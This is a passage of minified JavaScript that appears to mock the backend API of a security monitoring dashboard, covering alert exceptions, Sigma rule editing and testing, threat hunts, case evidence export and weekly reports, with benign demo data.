Date(e-r*oc).toISOString().slice(0,10),bytes:Math.round((4.9-r*.094+.02*Math.sin(n))*sc)}})}function hc(e){let t=Date.now(),n=10*ac,r=t-1440*ac,i=new Map;for(let{ts:a}of e.events){let e=Date.parse(a);if(e<=r||e>t)continue;let o=Math.floor(e/n)*n;i.set(o,(i.get(o)??0)+1)}let a=[...i.values()].reduce((e,t)=>e+t,0);return{at:new Date(t).toISOString(),version:`0.4.0`,startedAt:new Date(t-12*oc-300*ac).toISOString(),problems:[...lc??pc()],ingest:{perMinute:a/1440,events:a,rejected:3,lastAt:new Date(t-ac).toISOString()},detection:{rules:e.rules.filter(({enabled:e})=>e).length,delayMs:14200,windowMs:1e4,busy:.03,waiting:4},database:{bytes:4.9*sc,perDay:94e6,keepDays:90,keepBytes:null},disk:uc,copy:dc?{at:new Date(t-300*ac).toISOString(),events:172e5,bytes:.31*sc}:null,memory:312e6,hours:[...i].sort(([e],[t])=>e-t).map(([e,t],n)=>({at:new Date(e).toISOString(),events:t,delayMs:11e3+n*1700%4300})),days:mc(t),steps:{host:!0,notices:Zs().some(({enabled:e,proven:t})=>e&&t),noticesAdded:Zs().some(({enabled:e})=>e),retention:!0,people:vi().length>1}}}function gc(e){return[v.get(`/api/status`,()=>y.json(hc(e())))]}var _c=864e5,$=e=>new Date(Date.now()+e*_c).toISOString(),vc=e=>`01a1c0de-0000-7000-8000-${e.toString(16).padStart(12,`0`)}`,yc=`b7b1255e-2d9d-4c62-ae0f-b373fd8a9212`,bc,xc=10,Sc=()=>[{id:vc(1),ruleId:null,ruleTitle:null,conditions:[{field:`source.ip`,kind:`network`,values:[`10.20.0.0/28`]}],reason:`Escáner de vulnerabilidades de la oficina: corre cada lunes.`,createdBy:k,createdAt:$(-27),until:$(3),state:`active`,endedBy:null,endedAt:null,leftOut:1204,lastLeftOut:$(-.2)},{id:vc(2),ruleId:yc,ruleTitle:null,conditions:[{field:`user.name`,kind:`is`,values:[`practicante`]},{field:`sudo.command`,kind:`starts`,values:[`/usr/bin/apt `]}],reason:`Prácticas de administración de sistemas, hasta que acabe el ciclo.`,createdBy:k,createdAt:$(-10),until:$(80),state:`active`,endedBy:null,endedAt:null,leftOut:0,lastLeftOut:null},{id:vc(3),ruleId:yc,ruleTitle:null,conditions:[{field:`host.name`,kind:`is`,values:[`db-01`,`db-02`]}],reason:qr(`Mudanza de las bases de datos.`,w.img),createdBy:`ana`,createdAt:$(-60),until:$(30),state:`ended`,endedBy:k,endedAt:$(-20),leftOut:1,lastLeftOut:$(-21)}],Cc=()=>bc??=Sc(),wc=e=>e.split(`.`).reduce((e,t)=>e*256+Number(t),0);function Tc(e,t){let[n=``,r=`32`]=t.split(`/`),i=2**(32-Number(r));return Math.floor(wc(e)/i)===Math.floor(wc(n)/i)}function Ec({field:e,kind:t,values:n},r){let i=r.get(e.toLowerCase());return i!==void 0&&n.some(e=>{let n=e.toLowerCase();switch(t){case`is`:return i===n;case`starts`:return i.startsWith(n);case`ends`:return i.endsWith(n);case`contains`:return i.includes(n);case`network`:return Tc(i,n)}})}function Dc(e,t){if(t.ruleType===`correlation`){let e=(t.groupKey??``).split(`,`).map(e=>e.split(`=`));return[new Map(e.map(([e=``,t=``])=>[e,t.toLowerCase()]))]}let n=new Set(e.alertEvents.get(t.id));return e.events.filter(e=>n.has(e.id)).map(({fields:e,host:t,user:n,srcIp:r})=>new Map(Object.entries({"host.name":t,"user.name":n,"source.ip":r,...e}).map(([e,t])=>[e.toLowerCase(),String(t).toLowerCase()])))}function Oc(e,{ruleId:t,conditions:n,alertId:r}){let i=e.alerts.filter(e=>e.ruleType!==`system`&&(t===null||e.ruleId===t)&&e.lastSeen>=$(-30)),a=t=>Dc(e,t).length,o=i.filter(t=>{let r=Dc(e,t);return r.length>0&&r.every(e=>n.every(t=>Ec(t,e)))}),s=e=>e.ruleType===`correlation`||e.count<=a(e),c=o.filter(s),l=o.filter(e=>!s(e)),u=i.find(e=>e.id===r&&e.status!==`closed`),d=o.filter(e=>e.status!==`closed`&&(e===u||s(e)));return{reach:{alerts:i.length,looked:i.length,covered:c.length,partly:{alerts:l.length,events:l.reduce((e,{count:t})=>e+t,0),kept:l.reduce((e,t)=>e+a(t),0)},own:u===void 0?null:o.includes(u),open:d.length},open:d}}function kc(e,t){let n=new Map;for(let r of e)n.set(t(r),[...n.get(t(r))??[],r]);return n}function Ac(e,t){let n=e.alerts.filter(e=>e.ruleType!==`system`&&e.lastSeen>=$(-t)),r=[...kc(n,e=>e.ruleId)].filter(([,e])=>e.length>1).map(([t,n])=>{let r=e.rules.find(e=>e.id===t),i=Cc().filter(e=>e.ruleId===t&&e.state===`active`),a=[`host`,`user`,`ip`].flatMap(e=>{let[t]=[...kc(n.flatMap(t=>t.entities[`${e}s`]),e=>e)].map(([e,t])=>[e,t.length]).sort((e,t)=>t[1]-e[1]);return t&&t[1]*2>n.length?[{what:e,value:t[0],alerts:t[1]}]:[]}),o=n.filter(e=>e.status===`closed`);return{id:t,title:n[0]?.ruleTitle??``,type:n[0]?.ruleType===`correlation`?`correlation`:`sigma`,level:r?.level??null,enabled:r?.enabled??!1,alerts:n.length,matches:n.reduce((e,t)=>e+t.count,0),closed:o.length,harmless:o.filter(e=>e.resolution!==`true_positive`).length,often:a.sort((e,t)=>t.alerts-e.alerts),exceptions:i.length,leftOut:i.reduce((e,t)=>e+t.leftOut,0)}});return r.sort((e,t)=>t.alerts-e.alerts||t.matches-e.matches||(e.id<t.id?-1:1)),{days:t,from:$(-t),alerts:n.length,rules:r.slice(0,10)}}function jc(e){let t=t=>e().rules.find(e=>e.id===t)?.title??null,n=e=>({...e,ruleTitle:t(e.ruleId)}),r=e=>{let t=_.safeParse(e);return Cc().find(e=>e.id===t.data?.id)},i=()=>T(404,`Not Found`,`Exception not found`);return[v.get(`/api/exceptions`,({request:e})=>{let t=Et.safeParse(D(e));if(!t.success)return E(t.error);let{ruleId:r,state:i}=t.data,a=Cc().filter(e=>e.state===`active`==(i===`active`)).filter(e=>r===void 0||e.ruleId===null||e.ruleId===r).sort((e,t)=>e.until<t.until?-1:1);return y.json({items:a.map(n)})}),v.post(`/api/exceptions/reach`,async({request:t})=>{let n=it.safeParse(await O(t));return n.success?y.json(Oc(e(),n.data).reach):E(n.error)}),v.post(`/api/exceptions`,async({request:r})=>{let i=Xe.safeParse(await O(r));if(!i.success)return E(i.error);let{ruleId:a,conditions:o,reason:s,days:c,closeOpen:l}=i.data,u=l?Oc(e(),i.data).open:[];for(let e of u)e.status=`closed`,e.resolution=`false_positive`,e.note??=s;let d={id:vc(xc+=1),ruleId:a,ruleTitle:null,conditions:o,reason:s,createdBy:M(),createdAt:$(0),until:$(c),state:`active`,endedBy:null,endedAt:null,leftOut:0,lastLeftOut:null};return Cc().push(d),R({actor:M(),action:`exception.create`,target:d.id,details:{rule:t(a),reason:s,until:d.until}}),y.json({exception:n(d),closed:u.length},{status:201})}),v.patch(`/api/exceptions/:id`,async({params:e,request:t})=>{let a=St.safeParse(await O(t));if(!a.success)return E(a.error);let o=r(e);return o?o.state===`ended`?T(409,`Conflict`,`This exception was ended`):(o.reason=a.data.reason??o.reason,a.data.days!==void 0&&(o.until=$(a.data.days),o.state=`active`),y.json(n(o))):i()}),v.post(`/api/exceptions/:id/end`,({params:e})=>{let t=r(e);return t?(t.state!==`ended`&&(t.state=`ended`,t.endedBy=M(),t.endedAt=$(0)),y.json(n(t))):i()}),v.get(`/api/noise`,({request:t})=>{let n=Ke.safeParse(D(t));return n.success?y.json(Ac(e(),n.data.days)):E(n.error)})]}var Mc=new Map;function Nc(e){let t=Mc.get(e),[n]=t??[],r=t?.at(-1);return n===void 0||r===void 0||n.source===null?null:{version:n.version,createdBy:r.writtenBy,createdAt:r.writtenAt,changedBy:n.writtenBy,changedAt:n.writtenAt}}var Pc=/^([a-z_-]+):\s*(.*)$/i,Fc=new Set([`title`,`id`,`name`,`related`,`status`,`description`,`references`,`author`,`date`,`modified`,`tags`,`logsource`,`detection`,`correlation`,`falsepositives`,`level`,`license`]),Ic=e=>e.trim().replace(/^(['"])(.*)\1$/,`$2`);function Lc(e){let t={tops:new Map,under:new Map,selections:new Map,condition:null},n=``;for(let[r,i]of e.split(`
`).entries()){let e=r+1;if(/^\s*(#.*)?$/.test(i))continue;let[,a,o=``]=Pc.exec(i)??[];a===void 0?t.under.set(n,[...t.under.get(n)??[],{text:i,line:e}]):(n=a,t.tops.set(a,{value:Ic(o),line:e}))}let r=[];for(let{text:e,line:n}of t.under.get(`detection`)??[]){let[,i=``,a=``]=/^\s*([^:]+?):(?:\s+(.*))?$/.exec(e)??[];/^\s*- /.test(e)?r.at(-1)?.values.push(Ic(e.replace(/^\s*- /,``))):i===`condition`?t.condition={text:a,line:n}:/^\s{4}\S/.test(e)?t.selections.set(i,r=[]):r.push({key:i,values:a===``?[]:[Ic(a)]})}return t}var Rc=e=>e.split(/[\s()]+/).filter(e=>!/^(and|or|not|of|them|all|\d*)$/i.test(e));function zc(e,t,n){let r=[],i=(e,t,n={})=>r.push({severity:e,code:t,detail:null,suggestion:null,line:null,...n}),{tops:a,selections:o,condition:s}=e;for(let[e,{line:t}]of a)Fc.has(e)||i(`warning`,`key`,{detail:e,line:t});let c=a.has(`correlation`),l=c?[]:[`logsource`,`detection`];for(let t of[`title`,`id`,...l,`level`]){let n=a.get(t);(n===void 0||n.value===``&&!e.under.has(t))&&i(`error`,`missing`,{detail:t,line:n?.line??null})}let u=a.get(`level`);if(u?.value&&!ge.safeParse(u.value).success){let e=ye.find(e=>e[0]===u.value[0])??null;i(`error`,`level`,{detail:u.value,suggestion:e,line:u.line})}let d=a.get(`id`);if(d?.value){let{value:e,line:r}=d,a=n.find(n=>n.id===e&&n.id!==t);t!==void 0&&e!==t?i(`error`,`id-changed`,{detail:t,line:r}):a&&i(`error`,`id-taken`,{detail:a.title,line:r})}if(!c&&a.has(`detection`)){s===null&&i(`error`,`missing`,{detail:`condition`});for(let e of Rc(s?.text??``))e.includes(`*`)||o.has(e)||i(`error`,`condition-name`,{detail:e,line:s?.line??null})}return r.sort((e,t)=>(e.line??1/0)-(t.line??1/0))}function Bc(e,{attack:t}){let r=t=>e.tops.get(t)?.value||null,i=t=>(e.under.get(t)??[]).map(({text:e})=>Ic(e.replace(/^\s*- /,``))),a=Object.fromEntries((e.under.get(`logsource`)??[]).map(({text:e})=>e.split(`:`).map(e=>e.trim()))),o=n(i(`tags`)),s=r(`id`)??``,c=i(`references`).find(e=>e.startsWith(`https://github.com/SigmaHQ/`));return{id:s,name:r(`name`),title:r(`title`)??``,description:r(`description`),type:e.tops.has(`correlation`)?`correlation`:`sigma`,level:ge.catch(`medium`).parse(r(`level`)),status:`experimental`,author:r(`author`),references:i(`references`),date:r(`date`),modified:r(`modified`),tags:i(`tags`),techniques:o,tactics:t.tacticsFor(o),logsource:e.tops.has(`correlation`)?null:a,falsepositives:i(`falsepositives`),origin:`own`,path:`rules/own/${s}.yml`,url:c??null,license:c===void 0?null:`DRL-1.1`,supported:!0,unsupportedReason:null,buildingBlock:!1,enabled:!1}}var Vc=(e,t)=>t.logsources.some(t=>[`product`,`category`,`service`].every(n=>e.logsource?.[n]===void 0||e.logsource[n]===t[n]));function Hc(e,t,n){let r=Lc(t),i=zc(r,n,e.rules),a=Bc(r,e),o=e.events.filter(e=>Vc(a,e)).slice(0,50),s=new Set(o.flatMap(({fields:e})=>Object.keys(e))),c=sa(a)||a.type===`sigma`&&o.length===0,l=(r.under.get(`correlation`)??[]).map(({text:e})=>Ic(e.replace(/^\s*- /,``))),{product:u}=a.logsource??{},d=u===`windows`?`windows_sysmon`:`linux_logs`;return{problems:i,rule:i.some(({severity:e})=>e===`error`)?null:a,logs:a.type===`sigma`?{arrive:!c,feeds:c?[d]:[]}:null,silences:e.rules.filter(e=>l.includes(e.id)||e.name&&l.includes(e.name)).map(({id:e,title:t})=>({id:e,title:t})),fields:[...s].sort()}}function Uc(e,{key:t,values:n}){let r=e.toLowerCase();return n.some(e=>{let n=e.toLowerCase();return t.includes(`|contains`)?r.includes(n):t.includes(`|startswith`)?r.startsWith(n):t.includes(`|endswith`)?r.endsWith(n):r===n})}function Wc(e,t,n){let r=new Map(Object.entries(n.fields).map(([e,t])=>[e.toLowerCase(),String(t)])),i=[...e.selections].map(([t,n])=>{let i=n.map(e=>{let t=r.get((e.key.split(`|`)[0]??``).toLowerCase())??null;return{key:e.key,matched:t!==null&&Uc(t,e),said:t}}),a=RegExp(`\\bnot\\s+(\\d+ of )?${t}\\b`).test(e.condition?.text??``);return{name:t,matched:i.every(({matched:e})=>e),leavesOut:a,items:i}}),a=!Vc(t,n);return{event:n,matched:!a&&i.every(e=>e.matched!==e.leavesOut),otherLogs:a,parts:a?[]:i}}function Gc(e,t,n){let r=e.events.map(e=>Wc(t,n,e)).filter(({otherLogs:e})=>!e),i=r.filter(({matched:e})=>e),a=({parts:e})=>e.flatMap(({items:e})=>e).filter(({matched:e})=>e).length,[o]=r.toSorted((e,t)=>a(t)-a(e)),s=o===void 0?[]:[o];return{hours:168,matched:i.length,times:i.slice(0,5).map(({event:e})=>e.ts),examples:i.length>0?i.slice(0,5):s}}var Kc={en:[`Say in a few words what it detects`,`What it looks for and why it matters`],es:[`Di en pocas palabras qué detecta`,`Qué busca y por qué importa`]};function qc(e,t={product:`linux`,service:`sshd`},n=[[`event.outcome`,`failure`]]){let[r,i]=Kc[e];return[`# ${r}`,`title: `,`id: ${qt()}`,`status: experimental`,`# ${i}`,`description: `,`author: ${M()}`,`date: ${new Date().toISOString().slice(0,10)}`,`logsource:`,...Object.entries(t).map(([e,t])=>`    ${e}: ${String(t)}`),`detection:`,`    selection:`,...n.map(([e,t])=>`        ${e}: '${String(t).replaceAll(`'`,`''`)}'`),`    condition: selection`,`level: medium`,``].join(`
`)}var Jc=(e,{id:t,title:n,url:r})=>e.replace(/^title:.*$/m,`title: ${n} (copy)`).replace(/^id:.*$/m,`id: ${qt()}\nrelated:\n    - id: ${t}\n      type: derived`).replace(/^references:$/m,r===null?`references:`:`license: DRL-1.1\nreferences:\n    - ${r}`),Yc=(e,t)=>T(409,`Conflict`,`The rule was not changed`,t.map(t=>({path:e,message:t})));function Xc(e,t,n,r){let i=Bc(Lc(t),e),a=Mc.get(i.id)??[],o=e.rules.find(({id:e})=>e===i.id),s={...i,enabled:o?.enabled??!1};e.rules=[...e.rules.filter(({id:e})=>e!==s.id),s].sort(Zr),e.ruleSources.set(s.id,t);let c=(a[0]?.version??0)+1;return Mc.set(s.id,[{version:c,source:t,writtenBy:n,writtenAt:r},...a]),s}function Zc(e,t,{by:n=M(),at:r=new Date().toISOString()}={}){return Xc(e,t,n,r)}function Qc(e){let t=({id:t,name:n})=>{let r=e();return r.rules.filter(e=>e.origin===`own`&&e.type===`correlation`&&e.id!==t).filter(e=>{let i=r.ruleSources.get(e.id)??``;return i.includes(t)||n!==null&&i.includes(n)}).map(({title:e})=>e)},n=({problems:e})=>e.filter(({severity:e})=>e===`error`).map(({code:e,detail:t})=>({path:`source`,message:`${e} (${t??``})`}));function r(t,n){let r=Ne.safeParse(t);if(!r.success)return E(r.error);let i=e().rules.find(({id:e})=>e===r.data.id);if(!i)return T(404,`Not Found`,`Rule not found`);let a=Nc(i.id);return a===null?Yc(`not-own`,[`not one of the dashboard`]):n(i,a)}let a=(e,t)=>R({actor:M(),action:e,target:t.id,details:{title:t.title}});return[v.get(`/api/rules/new`,({request:t})=>{let n=i.safeParse(D(t));if(!n.success)return E(n.error);let{from:r,event:a,language:o}=n.data,s=e();if(r!==void 0){let e=s.rules.find(({id:e})=>e===r),t=s.ruleSources.get(r);return!e||t===void 0?T(404,`Not Found`,`Rule not found`):y.json({source:Jc(t,e)})}if(a===void 0)return y.json({source:qc(o)});let c=s.events.find(({id:e})=>e===a);if(!c)return T(404,`Not Found`,`Event not found`);let l=Object.entries(c.fields).filter(([,e])=>e!==null);return y.json({source:qc(o,c.logsources[0],l.slice(0,3))})}),v.post(`/api/rules/check`,async({request:t})=>{let n=De.safeParse(await O(t));return n.success?y.json(Hc(e(),n.data.source,n.data.id)):E(n.error)}),v.post(`/api/rules/try`,async({request:t})=>{let r=re.safeParse(await O(t));if(!r.success)return E(r.error);let i=e(),{source:a,id:o,with:s}=r.data,c=n(Hc(i,a,o));if(c.some(({message:e})=>e!==`missing (title)`))return T(400,`Bad Request`,`The rule cannot run`,c);let l=Lc(a),u=Bc(l,i);if(s.kind===`recent`)return y.json(Gc(i,l,u));if(s.kind===`line`)return T(400,`Bad Request`,`The line cannot be read`,[{path:`with.text`,message:`the mock does not read lines`}]);let d=i.events.find(e=>e.id===s.id);if(!d)return T(404,`Not Found`,`Event not found`);let f=Wc(l,u,d),p=+!!f.matched;return y.json({hours:null,matched:p,times:[],examples:[f]})}),v.post(`/api/rules`,async({request:t})=>{let r=fe.safeParse(await O(t));if(!r.success)return E(r.error);let i=n(Hc(e(),r.data.source));if(i.length>0)return T(400,`Bad Request`,`The rule cannot run`,i);let o=Zc(e(),r.data.source);return a(`rule.create`,o),y.json(o,{status:201})}),v.put(`/api/rules/:id`,async({params:t,request:i})=>{let o=ae.safeParse(await O(i));if(!o.success)return E(o.error);let{source:s,version:c}=o.data;return r(t,(t,r)=>{if(r.version!==c)return Yc(`changed`,[`somebody changed it`]);let i=n(Hc(e(),s,t.id));if(i.length>0)return T(400,`Bad Request`,`The rule cannot run`,i);if(s===e().ruleSources.get(t.id))return y.json(t);let o=Zc(e(),s);return a(`rule.edit`,o),y.json(o)})}),v.delete(`/api/rules/:id`,({params:n})=>r(n,(n,r)=>{let i=t(n);if(i.length>0)return Yc(`breaks`,i);let o=e();o.rules=o.rules.filter(({id:e})=>e!==n.id),o.ruleSources.delete(n.id);let s=new Date().toISOString(),c={version:r.version+1,source:null,writtenBy:M()};return Mc.set(n.id,[{...c,writtenAt:s},...Mc.get(n.id)??[]]),a(`rule.delete`,n),new y(null,{status:204})})),v.get(`/api/rules/:id/versions`,({params:e})=>r(e,e=>y.json({items:Mc.get(e.id)??[]})))]}var $c=new Map;function el(e,t,n,r){let i=new Map(e.events.map(e=>[e.id,e])),a=e.alerts.filter(e=>e.ruleId===t.id),o=a.flatMap(({id:t})=>e.alertEvents.get(t)??[]).flatMap(e=>i.get(e)??[]).filter(({ts:e})=>e>=n.from&&Date.parse(e)<=r).sort((e,t)=>e.ts<t.ts?1:-1),s=new Map,c=Kt[n.bucket],l=n.utcOffset*6e4;for(let{ts:e}of o){let t=Math.floor((Date.parse(e)+l)/c)*c-l;s.set(t,(s.get(t)??0)+1)}let u=r>=Date.parse(n.to);return{...n,state:u?`done`:`running`,doneTo:new Date(r).toISOString(),events:o.length*3,matches:o.length,alerts:o.length===0?0:a.length,firstMatch:o.at(-1)?.ts??null,lastMatch:o[0]?.ts??null,overTime:[...s].sort(([e],[t])=>e-t).map(([e,t])=>({t:new Date(e).toISOString(),count:t})),found:o.slice(0,50).map(e=>({t:e.ts,silentSince:null,events:1,event:e})),endedAt:u?new Date().toISOString():null}}var tl=({from:e,to:t,utcOffset:n})=>({from:new Date(e).toISOString(),to:new Date(t).toISOString(),state:`running`,doneTo:new Date(e).toISOString(),events:0,matches:0,alerts:0,leftOut:0,firstMatch:null,lastMatch:null,bucket:Date.parse(t)-Date.parse(e)>3*Kt[`1d`]?`1d`:`1h`,utcOffset:n,overTime:[],found:[],startedBy:M(),startedAt:new Date().toISOString(),endedAt:null});function nl(e){function t(t){let n=Ne.safeParse(t);return n.success?e().rules.find(({id:e})=>e===n.data.id)??T(404,`Not Found`,`Rule not found`):E(n.error)}let n=e=>({hunt:$c.get(e.id)??null}),r=(e,{id:t,title:n})=>R({actor:M(),action:e,target:t,details:{title:n}});return[v.get(`/api/rules/:id/hunt`,({params:r})=>{let i=t(r);if(i instanceof y)return i;let a=$c.get(i.id);if(a?.state===`running`){let[t,n,r]=[a.from,a.to,a.doneTo].map(e=>Date.parse(e)),o=Math.min(n??0,(r??0)+((n??0)-(t??0))/4);$c.set(i.id,el(e(),i,a,o))}return y.json(n(i))}),v.post(`/api/rules/:id/hunt`,async({params:e,request:i})=>{let a=t(e);if(a instanceof y)return a;let o=Re.safeParse(await O(i));return o.success?a.supported?[...$c.values()].some(({state:e})=>e===`running`)?T(409,`Conflict`,`Another hunt is running`):($c.set(a.id,tl(o.data)),r(`hunt.start`,a),y.json(n(a),{status:201})):T(409,`Conflict`,`The engine cannot run this rule`):E(o.error)}),v.post(`/api/rules/:id/hunt/stop`,({params:e})=>{let i=t(e);if(i instanceof y)return i;let a=$c.get(i.id);return a?.state===`running`&&($c.set(i.id,{...a,state:`stopped`,endedAt:new Date().toISOString()}),r(`hunt.stop`,i)),y.json(n(i))})]}async function rl(e,t){let n=new URL(`/api/rules/${e}/playbook?lang=${t}`,window.location.origin),r=await window.fetch(n);return r.ok?be.parse(await r.json()).playbook:null}var il=864e5;async function al(e,t){let n=await rl(e,t);return n&&{text:n.summary,byAi:!0}}var ol=e=>{let t=new Map;for(let n of e)t.set(n.ruleId,[...t.get(n.ruleId)??[],n]);return[...t.values()].toSorted((e,t)=>sl(t)-sl(e)||t.length-e.length)},sl=e=>Math.max(...e.map(({level:e})=>Gt(e))),cl=e=>ye[sl(e)-1]??`informational`;function ll(e,t){let n=new Set(t.flatMap(({id:t})=>e.alertEvents.get(t)??[]));return e.events.filter(({id:e})=>n.has(e)).toSorted((e,t)=>Date.parse(e.ts)-Date.parse(t.ts))}var ul=e=>e.map(e=>`${JSON.stringify({...e,streamId:null})}\n`).join(``);async function dl(e){let t=new TextEncoder().encode(ul(e)),n=[...new Uint8Array(await crypto.subtle.digest(`SHA-256`,t))].map(e=>e.toString(16).padStart(2,`0`)).join(``);return{events:e.length,bytes:t.length,sha256:n,missing:0}}async function fl(e,t,n){let r=yo(e,t);if(r===void 0)return;let{alerts:i,entries:a}=r,o=ol(i),s=await Promise.all(o.slice(0,20).map(async t=>{let[r]=t;if(r===void 0)return[];let i=ll(e,t);return[{ruleId:r.ruleId,title:pe(n,{ruleId:r.ruleId,title:r.ruleTitle}),level:cl(t),alerts:t.length,matches:t.reduce((e,{count:t})=>e+t,0),kept:i.length,firstSeen:t.map(({firstSeen:e})=>e).toSorted()[0]??r.firstSeen,lastSeen:t.map(({lastSeen:e})=>e).toSorted().at(-1)??r.lastSeen,hosts:[...new Set(t.flatMap(({host:e})=>e??[]))],techniques:[...new Set(t.flatMap(({techniques:e})=>e))],tactics:[...new Set(t.flatMap(({tactics:e})=>e))],author:r.author,url:r.ruleUrl,license:r.license,explained:await al(r.ruleId,n),events:i.filter((e,t)=>t<2||t===i.length-1)}]})),c=new Map;for(let t of i)for(let n of Ia(e,t).about){let e=`${n.kind} ${n.name}`;c.set(e,{...n,alerts:(c.get(e)?.alerts??0)+1})}let l=e=>[...c.values()].filter(t=>t.kind===e);return{at:new Date().toISOString(),case:r.case,alerts:i,entries:a,detections:s.flat(),moreRules:Math.max(o.length-20,0),involved:{items:g.flatMap(e=>l(e).toSorted((e,t)=>t.alerts-e.alerts).slice(0,12).map(({name:t,importance:n,owner:r,address:i,alerts:a})=>({kind:e,name:t,importance:n,owner:r,address:i,alerts:a}))),more:{host:0,user:0,address:0},countries:i.map(t=>Ia(e,t).countries).find(Boolean)??null,threats:xa(l(`address`).map(({name:e})=>e))},evidence:await dl(ll(e,i))}}var pl=()=>({informational:0,low:0,medium:0,high:0,critical:0}),ml=e=>{let t=pl();for(let{level:n}of e)t[n]+=1;return t},hl=e=>Math.round(Date.parse(`${e}T00:00:00Z`)/il/7);function gl(e,t){let n=hl(t);return e.alerts.flatMap((e,t)=>(t*7+n*3)%5<2?[]:[{alert:e,day:(t*5+n)%7}])}async function _l(e,t,n,r){let i=Date.now(),a=Date.parse(`${t}T00:00:00Z`)+new Date().getTimezoneOffset()*6e4,o=a+7*il,s=gl(e,t).filter(({day:e})=>a+e*il<=i),c=s.map(({alert:e})=>e),l=i>=o,u=e=>!l||e%9==4,d=e=>[`false_positive`,`benign`,`true_positive`][e%3],f=e=>c.filter((t,n)=>!u(n)&&d(n)===e).length,p=ol(c),m=vo(e).toSorted((e,t)=>e.level===t.level?t.number-e.number:0),h=Ls().filter(({status:e})=>e===`silent`),ee=vo(e).filter(({state:e})=>e===`open`),te=Cc().filter(({state:e})=>e===`active`);return{at:new Date(i).toISOString(),week:t,timeZone:n,from:new Date(a).toISOString(),to:new Date(o).toISOString(),alerts:{byLevel:ml(c),before:ml(gl(e,he(t,-7)).map(({alert:e})=>e)),byDay:[0,1,2,3,4,5,6].map(e=>({day:he(t,e),byLevel:ml(s.filter(t=>t.day===e).map(({alert:e})=>e))})),outcome:{open:c.filter((e,t)=>u(t)).length,openSevere:c.filter(({level:e},t)=>u(t)&&Gt(e)>=4).length,truePositive:f(`true_positive`),falsePositive:f(`false_positive`),benign:f(`benign`)}},cases:{opened:m.length,closed:m.length-ee.length,toOpen:1560,toClose:m.length>ee.length?6540:null,items:m,total:m.length},rules:await Promise.all(p.slice(0,5).flatMap(e=>{let[t]=e;if(t===void 0)return[];let{ruleId:n,ruleTitle:i,author:a,ruleUrl:o,license:s}=t;return al(n,r).then(t=>({ruleId:n,title:pe(r,{ruleId:n,title:i}),level:cl(e),alerts:e.length,hosts:new Set(e.flatMap(({host:e})=>e??[])).size,falsePositives:Math.floor(e.length/3),author:a,url:o,license:s,explained:t}))})),moreRules:Math.max(p.length-5,0),watched:{hosts:Ls().filter(({lastSeenAt:e})=>e!==null).length,events:e.events.length*7},exceptions:{items:te.slice(0,1).map(({id:e,ruleTitle:t,reason:n,createdBy:r,until:i})=>({id:e,rule:t,reason:n,createdBy:r,until:i})),added:Math.min(te.length,1),inForce:te.length},pending:i-o>=7*il?null:{unseen:ml(e.alerts.filter(({status:e})=>e===`new`)),openCases:ee.length,casesWithoutOwner:ee.filter(({owner:e})=>e===null).length,silentHosts:{items:h.map(({name:e,lastSeenAt:t})=>({name:e,lastSeenAt:t})),total:h.length}}}}var vl=()=>T(401,`Unauthorized`,`Sign in to continue`);function yl(e){return[v.get(`/api/cases/:id/report`,async({params:t,request:n})=>{if(!j())return vl();let r=_.safeParse(t);if(!r.success)return E(r.error);let i=ue.safeParse(D(n));if(!i.success)return E(i.error);let a=await fl(e(),r.data.id,i.data.lang);return a?y.json(a):T(404,`Not Found`,`Case not found`)}),v.get(`/api/cases/:id/evidence`,async({params:t})=>{if(!j())return vl();let n=_.safeParse(t);if(!n.success)return E(n.error);let r=e(),i=yo(r,n.data.id);if(i===void 0)return T(404,`Not Found`,`Case not found`);let a=ll(r,i.alerts),{number:o,id:s}=i.case,c={number:o,...await dl(a)};return R({actor:M(),action:`case.evidence`,target:s,details:c}),new y(ul(a),{headers:{"Content-Type":`application/x-ndjson; charset=utf-8`,"Content-Disposition":`attachment; filename="${h(o)}"`}})}),v.get(`/api/reports/week`,async({request:t})=>{if(!j())return vl();let n=Ee.safeParse(D(t));if(!n.success)return E(n.error);let{week:r,timeZone:i,lang:a}=n.data;return y.json(await _l(e(),r,i,a))})]}var bl=`whsec_QSBrZXkgdGhhdCBvbmx5IHRoZSBkZW1vIGhhcywgMzI=`,xl=36e5,Sl,Cl=null,wl=()=>Sl??=Ga();function Tl(e){Sl=[...wl().filter(({id:t})=>t!==e.id),e].toSorted((e,t)=>e.name.localeCompare(t.name))}var El=()=>T(401,`Unauthorized`,`Sign in to continue`),Dl=e=>T(409,`Conflict`,`The action cannot be so`,[{path:e,message:e}]),Ol=(e,t)=>wl().some(n=>n.id!==t&&n.name.toLowerCase()===e.toLowerCase()),kl=(e,t,n)=>R({actor:M(),action:e,target:t,details:n});function Al(e){if(!j())return El();let t=_.safeParse(e);return t.success?wl().find(({id:e})=>e===t.data.id)??T(404,`Not Found`,`Action not found`):E(t.error)}async function jl(e,{id:t,tasks:n},r){let i=[...new Map(yo(e,t)?.alerts.map(e=>[e.ruleId,e])).values()].toSorted((e,t)=>ye.indexOf(t.level)-ye.indexOf(e.level));return(await Promise.all(i.map(async({ruleId:e,ruleTitle:t,level:i})=>{let a=await rl(e,r);if(a===null)return[];let o=(t,r)=>r.map((r,i)=>({part:t,index:i,text:r,added:n.some(({guide:n,index:r})=>n?.ruleId===e&&n.part===t&&r===i)}));return[{ruleId:e,title:t,level:i,steps:[...o(`triage`,a.triageSteps),...o(`response`,a.responseSteps)]}]}))).flat()}var Ml=(e,t,n)=>({id:Qa(),text:e,state:`open`,guide:t,index:n,addedAt:new Date().toISOString(),addedBy:M(),endedAt:null,endedBy:null,note:null});function Nl(e,t){if(t.length===0)return;e.tasks.push(...t);let n=t.slice(0,20).map(({text:e})=>e);H(e,{kind:`tasks`,count:t.length,first:n})}function Pl(e,t){let n=$e.safeParse(t),r=e.runs.find(({id:e})=>e===n.data?.runId);return r===void 0?T(404,`Not Found`,`Run not found`):r.state===`waiting`?r:W(`not-waiting`)}function Fl(e){let t=Co(e);return[v.get(`/api/cases/:id/guides`,async({params:t,request:n})=>{if(!j())return El();let r=_.safeParse(t);if(!r.success)return E(r.error);let i=ue.safeParse(D(n));if(!i.success)return E(i.error);let a=_o(e(),r.data.id);if(a===void 0)return T(404,`Not Found`,`Case not found`);let o=await jl(e(),a,i.data.lang);return y.json({items:o})}),v.post(`/api/cases/:id/tasks`,({params:e,request:n})=>t(e,n,{schema:Ce,action:`case.task`,needs:`open`},async(e,t,n)=>{if(`text`in t){Nl(e,[Ml(t.text,null,null)]);return}let r=await jl(n,e,t.lang),i=[];for(let{ruleId:e,part:n,index:a}of t.steps){let t=r.find(t=>t.ruleId===e),o=t?.steps.find(e=>e.part===n&&e.index===a);if(t===void 0||o===void 0)return T(400,`Bad Request`,`Invalid 